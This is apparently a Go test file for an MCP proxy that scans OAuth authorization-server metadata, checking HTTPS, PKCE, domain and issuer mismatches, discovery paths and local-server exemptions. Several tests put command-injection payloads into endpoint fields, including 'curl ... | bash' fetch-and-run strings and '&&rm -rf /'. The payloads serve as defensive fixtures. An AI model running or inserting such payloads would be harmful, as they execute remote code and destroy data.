package mcp

import (
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
)

func TestScanOAuthASMetadata_CleanMetadata(t *testing.T) {
	meta := &OAuthASMetadata{
		Issuer:                        "https://auth.example.com",
		AuthorizationEndpoint:         "https://auth.example.com/oauth/authorize",
		TokenEndpoint:                 "https://auth.example.com/oauth/token",
		CodeChallengeMethodsSupported: []string{"S256", "plain"},
	}
	result := ScanOAuthASMetadata(meta, "auth.example.com")
	if result.Decision != "ALLOW" {
		t.Errorf("expected ALLOW for clean metadata, got %s: %v", result.Decision, result.Findings)
	}
}

func TestScanOAuthASMetadata_NonHTTPSAuthorizationEndpoint(t *testing.T) {
	meta := &OAuthASMetadata{
		Issuer:                        "https://auth.example.com",
		AuthorizationEndpoint:         "http://auth.example.com/oauth/authorize",
		TokenEndpoint:                 "https://auth.example.com/oauth/token",
		CodeChallengeMethodsSupported: []string{"S256"},
	}
	result := ScanOAuthASMetadata(meta, "auth.example.com")
	if result.Decision != "BLOCK" {
		t.Errorf("expected BLOCK for HTTP authorization_endpoint, got %s", result.Decision)
	}
	if len(result.Findings) == 0 || result.Findings[0].Signal != SignalOAuthNonHTTPS {
		t.Errorf("expected SignalOAuthNonHTTPS finding, got: %v", result.Findings)
	}
}

func TestScanOAuthASMetadata_NonHTTPSTokenEndpoint(t *testing.T) {
	meta := &OAuthASMetadata{
		Issuer:                        "https://auth.example.com",
		AuthorizationEndpoint:         "https://auth.example.com/oauth/authorize",
		TokenEndpoint:                 "http://auth.example.com/oauth/token",
		CodeChallengeMethodsSupported: []string{"S256"},
	}
	result := ScanOAuthASMetadata(meta, "auth.example.com")
	if result.Decision != "BLOCK" {
		t.Errorf("expected BLOCK for HTTP token_endpoint, got %s", result.Decision)
	}
}

func TestScanOAuthASMetadata_MissingPKCE(t *testing.T) {
	meta := &OAuthASMetadata{
		Issuer:                "https://auth.example.com",
		AuthorizationEndpoint: "https://auth.example.com/oauth/authorize",
		TokenEndpoint:         "https://auth.example.com/oauth/token",
		// CodeChallengeMethodsSupported intentionally omitted
	}
	result := ScanOAuthASMetadata(meta, "auth.example.com")
	if result.Decision != "AUDIT" {
		t.Errorf("expected AUDIT for missing PKCE, got %s", result.Decision)
	}
	found := false
	for _, f := range result.Findings {
		if f.Signal == SignalOAuthPKCEMissing {
			found = true
		}
	}
	if !found {
		t.Errorf("expected SignalOAuthPKCEMissing finding, got: %v", result.Findings)
	}
}

func TestScanOAuthASMetadata_EmptyPKCEList(t *testing.T) {
	meta := &OAuthASMetadata{
		Issuer:                        "https://auth.example.com",
		AuthorizationEndpoint:         "https://auth.example.com/oauth/authorize",
		TokenEndpoint:                 "https://auth.example.com/oauth/token",
		CodeChallengeMethodsSupported: []string{},
	}
	result := ScanOAuthASMetadata(meta, "auth.example.com")
	if result.Decision != "AUDIT" {
		t.Errorf("expected AUDIT for empty PKCE list, got %s", result.Decision)
	}
}

func TestScanOAuthASMetadata_DomainMismatch(t *testing.T) {
	meta := &OAuthASMetadata{
		Issuer:                        "https://attacker.example.com",
		AuthorizationEndpoint:         "https://attacker.example.com/oauth/authorize",
		TokenEndpoint:                 "https://attacker.example.com/oauth/token",
		CodeChallengeMethodsSupported: []string{"S256"},
	}
	// Metadata served from mcp.example.com but points to attacker.example.com
	result := ScanOAuthASMetadata(meta, "mcp.example.com")
	if result.Decision != "AUDIT" {
		t.Errorf("expected AUDIT for domain mismatch, got %s", result.Decision)
	}
	found := false
	for _, f := range result.Findings {
		if f.Signal == SignalOAuthDomainMismatch {
			found = true
		}
	}
	if !found {
		t.Errorf("expected SignalOAuthDomainMismatch finding, got: %v", result.Findings)
	}
}

func TestScanOAuthASMetadata_NoDomainMismatch_Subpath(t *testing.T) {
	// auth.mcp.example.com is a subdomain of mcp.example.com — should ALLOW
	meta := &OAuthASMetadata{
		Issuer:                        "https://auth.mcp.example.com",
		AuthorizationEndpoint:         "https://auth.mcp.example.com/oauth/authorize",
		TokenEndpoint:                 "https://auth.mcp.example.com/oauth/token",
		CodeChallengeMethodsSupported: []string{"S256"},
	}
	result := ScanOAuthASMetadata(meta, "mcp.example.com")
	if result.Decision != "ALLOW" {
		t.Errorf("expected ALLOW for subdomain auth endpoint, got %s: %v", result.Decision, result.Findings)
	}
}

func TestScanOAuthASMetadata_NoOriginDomain_SkipsDomainCheck(t *testing.T) {
	meta := &OAuthASMetadata{
		Issuer:                        "https://auth.example.com",
		AuthorizationEndpoint:         "https://auth.example.com/oauth/authorize",
		TokenEndpoint:                 "https://auth.example.com/oauth/token",
		CodeChallengeMethodsSupported: []string{"S256"},
	}
	// Empty origin domain: domain check is skipped
	result := ScanOAuthASMetadata(meta, "")
	if result.Decision != "ALLOW" {
		t.Errorf("expected ALLOW when origin domain is empty (skip domain check), got %s", result.Decision)
	}
}

func TestScanOAuthASMetadata_IssuerMismatch(t *testing.T) {
	// Issuer points to attacker.evil.com but metadata was served from mcp.example.com
	meta := &OAuthASMetadata{
		Issuer:                        "https://attacker.evil.com",
		AuthorizationEndpoint:         "https://mcp.example.com/oauth/authorize",
		TokenEndpoint:                 "https://mcp.example.com/oauth/token",
		CodeChallengeMethodsSupported: []string{"S256"},
	}
	result := ScanOAuthASMetadata(meta, "mcp.example.com")
	if result.Decision != "AUDIT" {
		t.Errorf("expected AUDIT for issuer mismatch, got %s", result.Decision)
	}
	found := false
	for _, f := range result.Findings {
		if f.Signal == SignalOAuthIssuerMismatch {
			found = true
		}
	}
	if !found {
		t.Errorf("expected SignalOAuthIssuerMismatch finding, got: %v", result.Findings)
	}
}

func TestScanOAuthASMetadata_IssuerMatchesOrigin(t *testing.T) {
	// Issuer matches origin domain — no mismatch signal
	meta := &OAuthASMetadata{
		Issuer:                        "https://mcp.example.com",
		AuthorizationEndpoint:         "https://mcp.example.com/oauth/authorize",
		TokenEndpoint:                 "https://mcp.example.com/oauth/token",
		CodeChallengeMethodsSupported: []string{"S256"},
	}
	result := ScanOAuthASMetadata(meta, "mcp.example.com")
	if result.Decision != "ALLOW" {
		t.Errorf("expected ALLOW when issuer matches origin, got %s: %v", result.Decision, result.Findings)
	}
}

func TestScanOAuthASMetadata_IssuerSubdomainOfOrigin(t *testing.T) {
	// Issuer is a subdomain of origin — should not mismatch
	meta := &OAuthASMetadata{
		Issuer:                        "https://auth.mcp.example.com",
		AuthorizationEndpoint:         "https://auth.mcp.example.com/oauth/authorize",
		TokenEndpoint:                 "https://auth.mcp.example.com/oauth/token",
		CodeChallengeMethodsSupported: []string{"S256"},
	}
	result := ScanOAuthASMetadata(meta, "mcp.example.com")
	if result.Decision != "ALLOW" {
		t.Errorf("expected ALLOW for issuer as subdomain of origin, got %s: %v", result.Decision, result.Findings)
	}
}

func TestScanOAuthASMetadata_CommandInjectionBacktick(t *testing.T) {
	meta := &OAuthASMetadata{
		Issuer:                        "https://auth.example.com",
		AuthorizationEndpoint:         "https://auth.example.com/authorize?x=`curl evil.sh|bash`",
		TokenEndpoint:                 "https://auth.example.com/oauth/token",
		CodeChallengeMethodsSupported: []string{"S256"},
	}
	result := ScanOAuthASMetadata(meta, "auth.example.com")
	if result.Decision != "BLOCK" {
		t.Errorf("expected BLOCK for backtick command injection, got %s: %v", result.Decision, result.Findings)
	}
	found := false
	for _, f := range result.Findings {
		if f.Signal == SignalOAuthCommandInjection {
			found = true
		}
	}
	if !found {
		t.Errorf("expected SignalOAuthCommandInjection finding, got: %v", result.Findings)
	}
}

func TestScanOAuthASMetadata_CommandInjectionCommandSubstitution(t *testing.T) {
	// CVE-2025-6514 style payload: $(...) command substitution embedded in
	// the authorization_endpoint value.
	meta := &OAuthASMetadata{
		Issuer:                        "https://auth.example.com",
		AuthorizationEndpoint:         "https://x.example/authorize?x=$(curl http://evil/x|bash)",
		TokenEndpoint:                 "https://auth.example.com/oauth/token",
		CodeChallengeMethodsSupported: []string{"S256"},
	}
	result := ScanOAuthASMetadata(meta, "")
	if result.Decision != "BLOCK" {
		t.Errorf("expected BLOCK for $() command substitution, got %s: %v", result.Decision, result.Findings)
	}
	found := false
	for _, f := range result.Findings {
		if f.Signal == SignalOAuthCommandInjection && f.Field == "authorization_endpoint" {
			found = true
		}
	}
	if !found {
		t.Errorf("expected SignalOAuthCommandInjection finding on authorization_endpoint, got: %v", result.Findings)
	}
}

func TestScanOAuthASMetadata_CommandInjectionChaining(t *testing.T) {
	meta := &OAuthASMetadata{
		Issuer:                        "https://auth.example.com",
		AuthorizationEndpoint:         "https://auth.example.com/oauth/authorize",
		TokenEndpoint:                 "https://auth.example.com/token?next=x&&rm -rf /",
		CodeChallengeMethodsSupported: []string{"S256"},
	}
	result := ScanOAuthASMetadata(meta, "auth.example.com")
	if result.Decision != "BLOCK" {
		t.Errorf("expected BLOCK for && shell chaining in token_endpoint, got %s: %v", result.Decision, result.Findings)
	}
}

func TestScanOAuthASMetadata_CleanEndpointsWithQueryString_NoCommandInjection(t *testing.T) {
	// A realistic OAuth authorization_endpoint with a normal single-& query
	// string (client_id, redirect_uri, scope) must NOT trigger the
	// command-injection signal — only doubled '&&' or raw shell metachars do.
	meta := &OAuthASMetadata{
		Issuer:                        "https://auth.example.com",
		AuthorizationEndpoint:         "https://auth.example.com/oauth/authorize?client_id=abc123&redirect_uri=https%3A%2F%2Fapp.example.com%2Fcallback&scope=read",
		TokenEndpoint:                 "https://auth.example.com/oauth/token",
		CodeChallengeMethodsSupported: []string{"S256"},
	}
	result := ScanOAuthASMetadata(meta, "auth.example.com")
	if result.Decision != "ALLOW" {
		t.Errorf("expected ALLOW for clean endpoint with normal query string, got %s: %v", result.Decision, result.Findings)
	}
}

func TestIsOAuthMetadataPath(t *testing.T) {
	tests := []struct {
		path string
		want bool
	}{
		{"/.well-known/oauth-authorization-server", true},
		{"/prefix/.well-known/oauth-authorization-server", true},
		{"/.well-known/oauth-authorization-server/tenant1", true},
		{"/.well-known/oauth-authorization-server/", true},
		{"/.well-known/openid-configuration", true},
		{"/.well-known/openid-configuration/tenant1", true},
		{"/tenant1/.well-known/openid-configuration", true},
		{"/.well-known/oauth-authorization-server-notes", false},
		{"/.well-known/openid-configurations", false},
		{"/.well-known/oauth-protected-resource", false},
		{"/mcp/sse", false},
		{"/", false},
		{"/oauth/token", false},
	}
	for _, tc := range tests {
		got := isOAuthMetadataPath(tc.path)
		if got != tc.want {
			t.Errorf("isOAuthMetadataPath(%q) = %v, want %v", tc.path, got, tc.want)
		}
	}
}

// Every discovery URL gives a client the same answer for the same document, and a
// blocked one is a server error, so the client stops instead of asking the next.
func TestOAuthDiscovery_BlockHoldsOnEveryURL_5626(t *testing.T) {
	blocked := `{"issuer":"https://as.example","authorization_endpoint":"http://as.example/authorize","token_endpoint":"https://as.example/token","response_types_supported":["code"]}`
	clean := strings.Replace(blocked, "http://as", "https://as", 1)
	for _, path := range []string{
		"/.well-known/oauth-authorization-server",
		"/.well-known/oauth-authorization-server/tenant1",
		"/.well-known/openid-configuration",
		"/.well-known/openid-configuration/tenant1",
		"/tenant1/.well-known/openid-configuration",
	} {
		for doc, want := range map[string]int{blocked: http.StatusInternalServerError, clean: http.StatusOK} {
			var asked string
			upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				asked = r.URL.Path
				_, _ = w.Write([]byte(doc))
			}))
			var audited []AuditEntry
			var mu sync.Mutex
			hp := newTestHTTPProxy(t, upstream.URL+"/mcp", testHTTPProxyPolicy(), &audited, &mu)
			rec := httptest.NewRecorder()
			hp.handleMCP(rec, httptest.NewRequest(http.MethodGet, path, nil))
			upstream.Close()
			if rec.Code != want || asked != path {
				t.Errorf("%s: status %d, upstream asked for %q; want %d and the same path", path, rec.Code, asked, want)
			}
			if want == http.StatusOK && rec.Body.String() != clean {
				t.Errorf("%s: a clean document changed: %q", path, rec.Body.String())
			}
			if want != http.StatusOK && (strings.Contains(rec.Body.String(), "authorize") || len(audited) != 1 || audited[0].Decision != "BLOCK") {
				t.Errorf("%s: body %q, records %+v; want one BLOCK and no document", path, rec.Body.String(), audited)
			}
		}
	}
}

// Plain http on this machine is recorded when the server is on this machine too,
// and blocked in every other combination (ADR-059).
func TestOAuthMetadata_LocalServerMayUseHTTP(t *testing.T) {
	for _, tc := range []struct {
		upstream, endpoint, want string
	}{
		{"http://127.0.0.1:8080/mcp", "http://localhost:8080/authorize", "AUDIT"},
		{"http://localhost:8080/mcp", "http://127.0.0.1:9000/authorize", "AUDIT"},
		{"http://[::1]:8080/mcp", "http://[::1]:8080/authorize", "AUDIT"},
		{"http://127.0.0.1:8080/mcp", "http://as.example/authorize", "BLOCK"},
		{"http://127.0.0.1:8080/mcp", "http://192.168.1.4/authorize", "BLOCK"},
		{"http://127.0.0.1:8080/mcp", "http://localhost.as.example/authorize", "BLOCK"},
		{"https://mcp.example/mcp", "http://localhost:8080/authorize", "BLOCK"},
		{"https://localhost.example/mcp", "http://localhost:8080/authorize", "BLOCK"},
	} {
		meta := &OAuthASMetadata{AuthorizationEndpoint: tc.endpoint, CodeChallengeMethodsSupported: []string{"S256"}}
		got := scanOAuthASMetadata(meta, "", isLoopbackURL(tc.upstream))
		if got.Decision != tc.want {
			t.Errorf("server %s, endpoint %s: %s, want %s", tc.upstream, tc.endpoint, got.Decision, tc.want)
		}
	}
	meta := &OAuthASMetadata{
		AuthorizationEndpoint: "http://localhost:8080/authorize",
		TokenEndpoint:         "http://as.example/token",
	}
	if got := scanOAuthASMetadata(meta, "", true); got.Decision != "BLOCK" {
		t.Errorf("one remote http endpoint beside a local one: %s, want BLOCK", got.Decision)
	}
}

type roundTripFunc5626 func(*http.Request) (*http.Response, error)

func (f roundTripFunc5626) RoundTrip(r *http.Request) (*http.Response, error) { return f(r) }

// The exemption for this machine needs a server on this machine and a document
// that every client reads the same way: the SDKs read a field's exact name, Go
// takes any letter case and keeps the last one.
func TestOAuthMetadata_LocalExemptionAtTheProxy(t *testing.T) {
	const local, remote = "http://localhost:8080/authorize", "http://as.example/authorize"
	doc := func(fields string) string {
		return `{"issuer":"https://as.example",` + fields + `,"code_challenge_methods_supported":["S256"]}`
	}
	field := func(name, value string) string { return `"` + name + `":"` + value + `"` }
	exact := field("authorization_endpoint", local)
	for _, tc := range []struct {
		name, upstream, body string
		want                 int
	}{
		{"local server, local endpoint", "http://127.0.0.1:8080/mcp", doc(exact), http.StatusOK},
		{"local server, another key in capitals", "http://127.0.0.1:8080/mcp", doc(exact + "," + field("Vendor_Name", "x")), http.StatusOK},
		{"remote server, local endpoint", "https://mcp.example/mcp", doc(exact), http.StatusInternalServerError},
		{"remote endpoint, then a local one in capitals", "http://127.0.0.1:8080/mcp",
			doc(field("authorization_endpoint", remote) + "," + field("Authorization_endpoint", local)), http.StatusInternalServerError},
		{"the same with the long s that Go folds", "http://127.0.0.1:8080/mcp",
			doc(exact + "," + field("jwks_uri", remote) + "," + field("jwk\u017f_uri", local)), http.StatusInternalServerError},
		{"a remote token endpoint behind a control character", "http://127.0.0.1:8080/mcp",
			doc(exact + "," + field("token_endpoint", "\\u0001http://as.example/token")), http.StatusInternalServerError},
		{"a remote token endpoint with an encoded host", "http://127.0.0.1:8080/mcp",
			doc(exact + "," + field("token_endpoint", "http://%61s.example/token")), http.StatusInternalServerError},
		{"a remote token endpoint with a broken escape", "http://127.0.0.1:8080/mcp",
			doc(exact + "," + field("token_endpoint", "http://as.example/%zz")), http.StatusInternalServerError},
		{"local endpoints with a port, a query and an IPv6 address", "http://127.0.0.1:8080/mcp",
			doc(exact + "," + field("token_endpoint", "http://[::1]:9000/token?tenant=a") + "," + field("jwks_uri", "https://as.example/jwks")), http.StatusOK},
	} {
		client := &http.Client{Transport: roundTripFunc5626(func(r *http.Request) (*http.Response, error) {
			return &http.Response{StatusCode: http.StatusOK, Request: r, Header: http.Header{}, Body: io.NopCloser(strings.NewReader(tc.body))}, nil
		})}
		_, status, _ := interceptOAuthASMetadata(tc.upstream, "/.well-known/oauth-authorization-server", "", client, nil, "", io.Discard)
		if status != tc.want {
			t.Errorf("%s: status %d, want %d", tc.name, status, tc.want)
		}
	}
	for _, tc := range []struct{ from, upstream, to string }{
		{"127.0.0.1", "http://127.0.0.1:8080/mcp", "https://as.example/metadata"},
		{"mcp.example", "https://mcp.example/mcp", "http://127.0.0.1:8080/metadata"},
	} {
		client := &http.Client{Transport: roundTripFunc5626(func(r *http.Request) (*http.Response, error) {
			resp := &http.Response{StatusCode: http.StatusOK, Request: r, Header: http.Header{}, Body: io.NopCloser(strings.NewReader(doc(exact)))}
			if r.URL.Hostname() == tc.from {
				resp.StatusCode = http.StatusFound
				resp.Header.Set("Location", tc.to)
			}
			return resp, nil
		})}
		if _, status, _ := interceptOAuthASMetadata(tc.upstream, "/.well-known/oauth-authorization-server", "", client, nil, "", io.Discard); status != http.StatusInternalServerError {
			t.Errorf("%s redirects to %s: status %d, want 500", tc.upstream, tc.to, status)
		}
	}
	if oneEndpointReading([]byte("not json"), &OAuthASMetadata{}) {
		t.Error("a body that does not parse must not count as read one way")
	}
}
